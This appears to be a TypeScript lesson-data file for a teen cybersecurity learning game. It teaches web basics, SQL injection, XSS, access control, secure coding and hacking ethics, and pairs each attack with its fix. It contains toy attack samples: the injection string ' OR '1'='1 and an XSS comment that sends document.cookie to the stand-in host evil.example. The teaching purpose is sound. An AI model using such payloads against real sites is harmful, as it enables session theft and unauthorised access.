/**
 * World 10: Code Fortress ("How apps break, and how to fix them"). Expert, ages 13+.
 *
 * Goals: client/server, requests and responses; injection (SQL and command) and
 * parameterised queries; cross-site scripting and output encoding; broken access
 * control (IDOR) and server-side checks; secure-coding habits (secrets, dependencies,
 * misconfiguration, error handling) mapped to the OWASP Top 10:2025; and the ethics
 * and law of hacking: permission, scope, responsible disclosure, bug bounties.
 *
 * Every attack is taught alongside its fix, using toy examples only.
 *
 * Sources: OWASP Top 10:2025 (A01 Broken Access Control … A10 Mishandling of
 * Exceptional Conditions); OWASP cheat sheets (SQL injection prevention, XSS
 * prevention); picoCTF web-exploitation category; Hacker101; TryHackMe "How the Web
 * Works"; CompTIA Security+ SY0-701 Domain 2; US CFAA and UK Computer Misuse Act.
 */
import type { Lesson } from "./types";

export const CODE_FORTRESS_LESSONS: Lesson[] = [
  {
    id: "w1",
    title: "How Websites Work",
    topic: "Clients, servers and requests",
    kind: "lesson",
    xp: 35,
    cards: [
      {
        emoji: "🍽️",
        heading: "The restaurant model",
        body: "Your browser is the **client** (a customer). The website is the **server** (the kitchen). You send a **request** (an order) and get a **response** (your meal).",
        visual: {
          kind: "flow",
          steps: [
            { icon: "🧑‍💻", label: "Browser (client)" },
            { icon: "📨", label: "Request: GET /profile" },
            { icon: "🖥️", label: "Server + database" },
            { icon: "📄", label: "Response: the page" },
          ],
        },
      },
      {
        emoji: "🎨",
        heading: "Front end and back end",
        body: "The **front end** runs in your browser: **HTML** (structure), **CSS** (style) and **JavaScript** (actions). The **back end** runs on the server and talks to a **database**.",
      },
      {
        emoji: "📨",
        heading: "What a request looks like",
        body: "Requests carry a **method** (GET to read, POST to send), a **path**, **headers** (like cookies) and sometimes **data** you typed in.",
        visual: {
          kind: "code",
          title: "HTTP request",
          lines: ["POST /login HTTP/1.1", "Host: shop.example", "Cookie: session=abc123", "", "username=maya&password=••••••"],
        },
      },
      {
        emoji: "⚠️",
        heading: "Rule #1: never trust input",
        body: "Anything from the client can be **changed** by the user: form fields, URLs, cookies, even hidden fields. Servers must **check everything**. Most web attacks break this rule.",
        deeper:
          "Browser developer tools (F12) let anyone see and edit requests, which is why client-side checks (like a JavaScript \"max 5 items\" rule) are convenience, not security. Only checks on the server count. Status codes tell you what happened: 200 OK, 403 Forbidden, 404 Not Found, 500 Server Error.",
      },
    ],
    quiz: [
      {
        type: "match",
        q: "Match each part to its job.",
        pairs: [
          { left: "HTML", right: "Page structure" },
          { left: "CSS", right: "How it looks" },
          { left: "JavaScript", right: "Actions in the browser" },
          { left: "Database", right: "Stores the site's data" },
        ],
        explain: "Front end (HTML/CSS/JS) in the browser; back end and database on the server.",
      },
      {
        q: "A shop's web page uses JavaScript to stop you ordering more than 5 items. Is that enough security?",
        options: [
          "No. Users can change client-side code, so the server must check too",
          "Yes, JavaScript can't be changed",
          "Yes, if the button is grey",
          "Only on mobile",
        ],
        answer: 0,
        explain: "Never trust the client. Real checks happen on the server.",
      },
      {
        q: "Which HTTP method is normally used to send login details?",
        options: ["POST", "GET", "DELETE", "PING"],
        answer: 0,
        explain: "POST sends data in the request body; GET is for reading pages.",
      },
    ],
  },
  {
    id: "w2",
    title: "Injection Attacks",
    topic: "SQL injection and the fix",
    kind: "lesson",
    xp: 35,
    cards: [
      {
        emoji: "💉",
        heading: "Data that becomes code",
        body: "**Injection** happens when an app mixes **user input** straight into a **command**. The attacker types something that the computer treats as **instructions** instead of data.",
      },
      {
        emoji: "🗃️",
        heading: "SQL injection",
        body: "Databases speak **SQL**. A login that glues your typing into a query can be fooled. Typing **' OR '1'='1** turns the check into \"**or 1 equals 1**\", which is always true!",
        visual: {
          kind: "code",
          title: "Unsafe login (don't do this!)",
          lines: [
            "query = \"SELECT * FROM users",
            "  WHERE name = '\" + input + \"'\"",
            "",
            "# input:  ' OR '1'='1",
            "# result: WHERE name = '' OR '1'='1'  → always true!",
          ],
          bad: [1, 4],
        },
      },
      {
        emoji: "🧪",
        heading: "The fix: parameterised queries",
        body: "Use **parameterised queries** (prepared statements). The query and the data travel **separately**, so input is always treated as plain **data**, never code.",
        visual: {
          kind: "code",
          title: "Safe login",
          lines: ["query = \"SELECT * FROM users WHERE name = ?\"", "db.run(query, [input])", "# input is always just data"],
          good: [0, 1],
        },
      },
      {
        emoji: "🧱",
        heading: "Other injections",
        body: "The same mistake hits **operating system commands**, **search filters** and even **AI prompts**. The cure is the same: keep **code** and **data** apart, and validate input.",
        deeper:
          "Injection is A05 in the OWASP Top 10:2025. Extra layers: allow-list input validation (\"must be 1–20 letters\"), least-privilege database accounts (the web app can't drop tables), and ORMs that parameterise for you. SQL injection has caused some of history's biggest breaches, yet it's been preventable for over 20 years.",
      },
    ],
    quiz: [
      {
        q: "What's the root cause of injection attacks?",
        options: ["User input is mixed directly into commands", "The website uses too many colours", "Passwords are too long", "The server is too fast"],
        answer: 0,
        explain: "When data is glued into code, crafted data can become code.",
      },
      {
        q: "What's the best fix for SQL injection?",
        options: ["Parameterised queries (prepared statements)", "Hiding the login page", "Blocking the letter O", "Making the database bigger"],
        answer: 0,
        explain: "Parameters keep data separate from the query, so it can never run as code.",
      },
      {
        q: "Why does ' OR '1'='1 trick an unsafe login?",
        options: [
          "It adds a condition that's always true",
          "It guesses the real password",
          "It deletes the database",
          "It turns off the internet",
        ],
        answer: 0,
        explain: "\"OR 1=1\" makes the WHERE check pass for every row.",
      },
    ],
  },
  {
    id: "w3",
    title: "Cross-Site Scripting",
    topic: "XSS and output encoding",
    kind: "lesson",
    xp: 35,
    cards: [
      {
        emoji: "📜",
        heading: "Scripts in the comments",
        body: "**Cross-site scripting (XSS)** is when an attacker gets their **JavaScript** to run in **other people's** browsers, for example by posting a comment containing a script.",
        visual: {
          kind: "code",
          title: "A malicious comment",
          lines: ["Great video!! <script>", "  sendTo('evil.example', document.cookie)", "</script>"],
          bad: [1],
        },
      },
      {
        emoji: "🍪",
        heading: "Why it's dangerous",
        body: "The script runs **as if the site wrote it**. It can steal **session cookies**, change the page, or perform actions **as the victim**.",
      },
      {
        emoji: "🧼",
        heading: "The fix: encode output",
        body: "Treat user content as **text**, not code. **Output encoding** turns **<script>** into harmless characters that display instead of running. Modern frameworks do this by default; don't switch it off!",
        visual: {
          kind: "compare",
          left: { title: "Unsafe", tone: "bad", items: ["<script> runs", "Cookie stolen"] },
          right: { title: "Encoded", tone: "good", items: ["&lt;script&gt; shows as text", "Nothing runs"] },
        },
      },
      {
        emoji: "🛡️",
        heading: "Extra shields",
        body: "**Content Security Policy** (CSP) tells browsers which scripts are allowed. **HttpOnly** cookies can't be read by JavaScript at all.",
        deeper:
          "XSS comes in stored (saved in the database), reflected (bounced off a URL) and DOM-based (client-side code) forms. A related attack, CSRF (cross-site request forgery), tricks your browser into sending a request you didn't intend; defenses include anti-CSRF tokens and SameSite cookies. In OWASP 2025, XSS falls under A05 Injection.",
      },
    ],
    quiz: [
      {
        q: "In XSS, whose browser runs the attacker's script?",
        options: ["Other users who view the page", "Only the attacker's", "The database's", "Nobody's"],
        answer: 0,
        explain: "That's what makes it cross-site: victims run code they never chose.",
      },
      {
        q: "What's the main fix for XSS?",
        options: ["Encode user content so it displays as text", "Ban all comments forever", "Use a longer password", "Make the font bigger"],
        answer: 0,
        explain: "Output encoding (plus CSP and HttpOnly cookies) stops scripts from running.",
      },
      {
        type: "sort",
        q: "Helps against XSS, or doesn't?",
        bins: ["Helps", "Doesn't help"],
        items: [
          { text: "Output encoding", bin: 0, why: "Turns code into harmless text." },
          { text: "Content Security Policy", bin: 0, why: "Limits which scripts can run." },
          { text: "HttpOnly cookies", bin: 0, why: "Scripts can't read them." },
          { text: "A bigger server", bin: 1, why: "Size doesn't change how input is handled." },
        ],
        explain: "Encoding, CSP and HttpOnly are the XSS shield trio.",
      },
    ],
  },
  {
    id: "wr",
    title: "Recharge Station",
    topic: "Code Fortress review",
    kind: "review",
    xp: 35,
    cards: [
      {
        emoji: "🔋",
        heading: "Fortress recharge",
        body: "Developers who remember these rules write safer code. Recall them now!",
      },
      {
        emoji: "⚠️",
        heading: "Key fact: input",
        body: "**Never trust input.** Check everything on the **server**.",
      },
      {
        emoji: "🧪",
        heading: "Key fact: the fixes",
        body: "**Injection → parameterised queries.** **XSS → output encoding + CSP.**",
      },
    ],
    quiz: [
      {
        type: "match",
        q: "Match each attack to its fix.",
        pairs: [
          { left: "SQL injection", right: "Parameterised queries" },
          { left: "XSS", right: "Output encoding" },
          { left: "Edited client-side limits", right: "Server-side validation" },
        ],
        explain: "Keep code and data apart, and check everything on the server.",
      },
    ],
  },
  {
    id: "w4",
    title: "Broken Access Control",
    topic: "IDOR and the OWASP Top 10",
    kind: "lesson",
    xp: 40,
    cards: [
      {
        emoji: "🚪",
        heading: "The #1 web risk",
        body: "**Broken access control** is **number one** on the OWASP Top 10:2025. It means users can do things they **shouldn't**, like see other people's data or use admin features.",
      },
      {
        emoji: "🔢",
        heading: "Change one number…",
        body: "Your receipt is at **/orders/1001**. What if you type **/orders/1002**? If the server shows **someone else's** order, that's an **IDOR** (insecure direct object reference).",
        visual: {
          kind: "browser",
          url: "https://shop.example/orders/1002",
          secure: true,
          title: "Order #1002 — Jordan K.",
          body: "Shipping address: 42 Elm St…  😬 This isn't your order!",
          warning: "Server forgot to check who owns order 1002",
        },
      },
      {
        emoji: "✅",
        heading: "The fix",
        body: "On **every** request, the server must check: is this user **logged in**, and are they **allowed** to see **this exact thing**? Deny by default.",
      },
      {
        emoji: "🔟",
        heading: "OWASP Top 10:2025",
        body: "The web's most famous risk list. Developers use it as a checklist.",
        visual: {
          kind: "grid",
          items: [
            { icon: "1️⃣", label: "Broken Access Control" },
            { icon: "2️⃣", label: "Security Misconfiguration" },
            { icon: "3️⃣", label: "Software Supply Chain Failures" },
            { icon: "4️⃣", label: "Cryptographic Failures" },
            { icon: "5️⃣", label: "Injection" },
            { icon: "6️⃣", label: "Insecure Design" },
            { icon: "7️⃣", label: "Authentication Failures" },
            { icon: "8️⃣", label: "Software or Data Integrity Failures" },
            { icon: "9️⃣", label: "Logging & Alerting Failures" },
            { icon: "🔟", label: "Mishandling of Exceptional Conditions" },
          ],
        },
        deeper:
          "The 2025 list added Software Supply Chain Failures and Mishandling of Exceptional Conditions, and folded Server-Side Request Forgery (SSRF) into Broken Access Control. OWASP builds it from data on hundreds of thousands of real applications plus a community survey.",
      },
    ],
    quiz: [
      {
        q: "You change /profile?id=55 to /profile?id=56 and see a stranger's profile. What's the bug?",
        options: ["Broken access control (IDOR)", "SQL injection", "A slow server", "A cookie banner bug"],
        answer: 0,
        explain: "The server didn't check that you're allowed to view profile 56.",
      },
      {
        q: "What's number one on the OWASP Top 10:2025?",
        options: ["Broken Access Control", "Injection", "Weak fonts", "Slow loading"],
        answer: 0,
        explain: "Access control problems are found in more apps than any other category.",
      },
      {
        q: "Where must access checks happen?",
        options: ["On the server, for every request", "Only in the browser", "Only on the login page", "Once a year"],
        answer: 0,
        explain: "Hiding a button isn't security. The server checks every request.",
      },
    ],
  },
  {
    id: "w5",
    title: "Secure Coding Habits",
    topic: "Secrets, dependencies, configuration and errors",
    kind: "lesson",
    xp: 40,
    cards: [
      {
        emoji: "🤫",
        heading: "Keep secrets out of code",
        body: "Never put **passwords** or **API keys** in code you share. Bots scan public code sites for leaked keys **within minutes**. Use **environment variables** or a **secrets manager**.",
        visual: {
          kind: "code",
          title: "config.js",
          lines: ["const API_KEY = \"sk_live_9f8a...\"  // 😱 leaked!", "const API_KEY = process.env.API_KEY // ✅ loaded safely"],
          bad: [0],
          good: [1],
        },
      },
      {
        emoji: "📦",
        heading: "Your code's ingredients",
        body: "Apps are built from hundreds of **open-source packages**. If one is hacked or outdated, so is your app. That's a **supply chain** risk. Keep dependencies **updated** and use trusted ones.",
      },
      {
        emoji: "⚙️",
        heading: "Misconfiguration",
        body: "**Default passwords**, debug mode left **on**, storage left **public**, and unnecessary features enabled are #2 on the OWASP list. Ship with **secure defaults**.",
      },
      {
        emoji: "🧯",
        heading: "Fail safely",
        body: "When something breaks, show users a **simple error**, not a stack trace full of secrets. And if a check **crashes**, the app should **deny** access, not allow it (\"**fail closed**\").",
        deeper:
          "Practices that help: code review, automated scanners (SAST for code, DAST for running apps, SCA for dependencies), a software bill of materials (SBOM), signing releases, least-privilege service accounts, and security tests in the build pipeline. \"Shift left\" means thinking about security from the design stage, not after launch.",
      },
    ],
    quiz: [
      {
        q: "A developer pushes code with an API key inside to a public repo. What's likely to happen?",
        options: ["Bots find and abuse the key quickly", "Nothing, nobody reads code", "The key stops working on its own", "The code runs faster"],
        answer: 0,
        explain: "Leaked keys are scanned for constantly. Rotate the key immediately and use a secrets manager.",
      },
      {
        type: "sort",
        q: "Secure habit or security smell?",
        bins: ["Secure habit", "Security smell"],
        items: [
          { text: "Keeping dependencies updated", bin: 0, why: "Patches known holes in your ingredients." },
          { text: "Debug mode on in production", bin: 1, why: "Exposes internals to attackers." },
          { text: "Showing generic error messages", bin: 0, why: "No secrets leaked in errors." },
          { text: "Admin login: admin / admin", bin: 1, why: "Default credentials are tried first." },
          { text: "Secrets in environment variables", bin: 0, why: "Kept out of the code." },
        ],
        explain: "Secure defaults, updated ingredients, no secrets in code, and safe failures.",
      },
      {
        q: "An access check crashes with an error. What should a well-designed app do?",
        options: ["Deny access (fail closed)", "Allow access so users aren't annoyed", "Show the full error to the user", "Restart the internet"],
        answer: 0,
        explain: "Failing closed means errors never accidentally open the door.",
      },
    ],
  },
  {
    id: "w6",
    title: "Bug Bounties & Hacker Ethics",
    topic: "Permission, the law and responsible disclosure",
    kind: "lesson",
    xp: 40,
    cards: [
      {
        emoji: "🎩",
        heading: "Hats of many colours",
        body: "**White-hat** hackers find holes **with permission** to help fix them. **Black-hat** hackers break in to cause harm. \"**Grey-hat**\" hacking without permission is still **illegal**, even with good intentions.",
        visual: {
          kind: "compare",
          left: { title: "White hat", tone: "good", items: ["Has permission", "Stays in scope", "Reports privately"] },
          right: { title: "Black hat", tone: "bad", items: ["No permission", "Causes harm", "Steals or sells data"] },
        },
      },
      {
        emoji: "⚖️",
        heading: "Permission is everything",
        body: "Laws like the US **Computer Fraud and Abuse Act** and the UK **Computer Misuse Act** make unauthorised access a crime. **Only test systems you own or have written permission to test.**",
      },
      {
        emoji: "💰",
        heading: "Bug bounties",
        body: "Many companies run **bug bounty** programs: they invite hackers to find bugs within a **scope** and pay rewards. It's a legal way to practise on real systems and get paid.",
      },
      {
        emoji: "📬",
        heading: "Responsible disclosure",
        body: "Found a bug by accident? **Don't** poke further or share it publicly. **Report** it privately (look for a **security.txt** or \"report a vulnerability\" page) and give them time to **fix** it.",
        deeper:
          "Coordinated disclosure usually means reporting privately, agreeing a timeline (often 90 days), and publishing details only after a fix. Vulnerabilities get CVE identifiers and CVSS severity scores. Legal practice grounds include CTFs, picoCTF, Hack The Box, TryHackMe and intentionally vulnerable apps like OWASP Juice Shop that you run yourself.",
      },
    ],
    quiz: [
      {
        q: "You think your school's website might be vulnerable. What's the right move?",
        options: [
          "Don't test it. Tell the school's IT team privately",
          "Try to hack it to prove it",
          "Post about it on social media",
          "Tell friends to try it",
        ],
        answer: 0,
        explain: "Without permission, testing is illegal. Private reporting is the ethical path.",
      },
      {
        q: "What makes a hacker a white hat?",
        options: ["Permission and the goal of fixing problems", "Wearing a white hat", "Being really skilled", "Hacking only on weekends"],
        answer: 0,
        explain: "Authorisation and intent are the difference, not skill.",
      },
      {
        type: "order",
        q: "Put responsible disclosure in order.",
        steps: ["Stop testing once you find the bug", "Report it privately to the owner", "Give them time to fix it", "Share details only after it's fixed"],
        explain: "That's how researchers protect users while getting bugs fixed.",
      },
    ],
  },
  {
    id: "wb",
    title: "Boss: Injecto's Fortress",
    topic: "Code Fortress review",
    kind: "boss",
    xp: 110,
    cards: [
      {
        emoji: "🦹‍♂️",
        heading: "Injecto has taken the Fortress!",
        body: "Injecto turns **data into code** and slips through every unchecked door. As the Fortress's security reviewer, find each flaw and pick the **right fix**!",
      },
    ],
    quiz: [
      {
        q: "Code review: query = \"SELECT * FROM items WHERE id = \" + userInput. What's wrong?",
        options: ["SQL injection risk. Use a parameterised query", "Nothing at all", "It should use more capital letters", "It needs a bigger database"],
        answer: 0,
        explain: "Gluing input into SQL lets attackers inject commands.",
        visual: {
          kind: "code",
          title: "items.js",
          lines: ["const q = \"SELECT * FROM items WHERE id = \" + userInput", "db.run(q)"],
          bad: [0],
        },
      },
      {
        type: "match",
        q: "Match the bug to the OWASP category.",
        pairs: [
          { left: "Viewing /invoice/2 when you own /invoice/1", right: "Broken Access Control" },
          { left: "Leaving admin/admin as the login", right: "Security Misconfiguration" },
          { left: "A hacked open-source package", right: "Software Supply Chain Failures" },
          { left: "Storing passwords unhashed", right: "Cryptographic Failures" },
        ],
        explain: "Knowing the categories helps teams find and fix bugs faster.",
      },
      {
        q: "A comment box lets someone post a <script> that runs for every visitor. What's the attack and fix?",
        options: ["XSS; encode output and add a CSP", "DDoS; buy more servers", "Phishing; send an email", "IDOR; change the URL"],
        answer: 0,
        explain: "Scripts running in other users' browsers = XSS. Encode output so it shows as text.",
      },
      {
        q: "You accidentally spot a bug in a game's website while playing. What does an ethical hacker do?",
        options: ["Report it privately through the company's security contact", "Exploit it for free items", "Sell it online", "Post a how-to video"],
        answer: 0,
        explain: "Responsible disclosure protects players and keeps you on the right side of the law.",
      },
    ],
  },
];
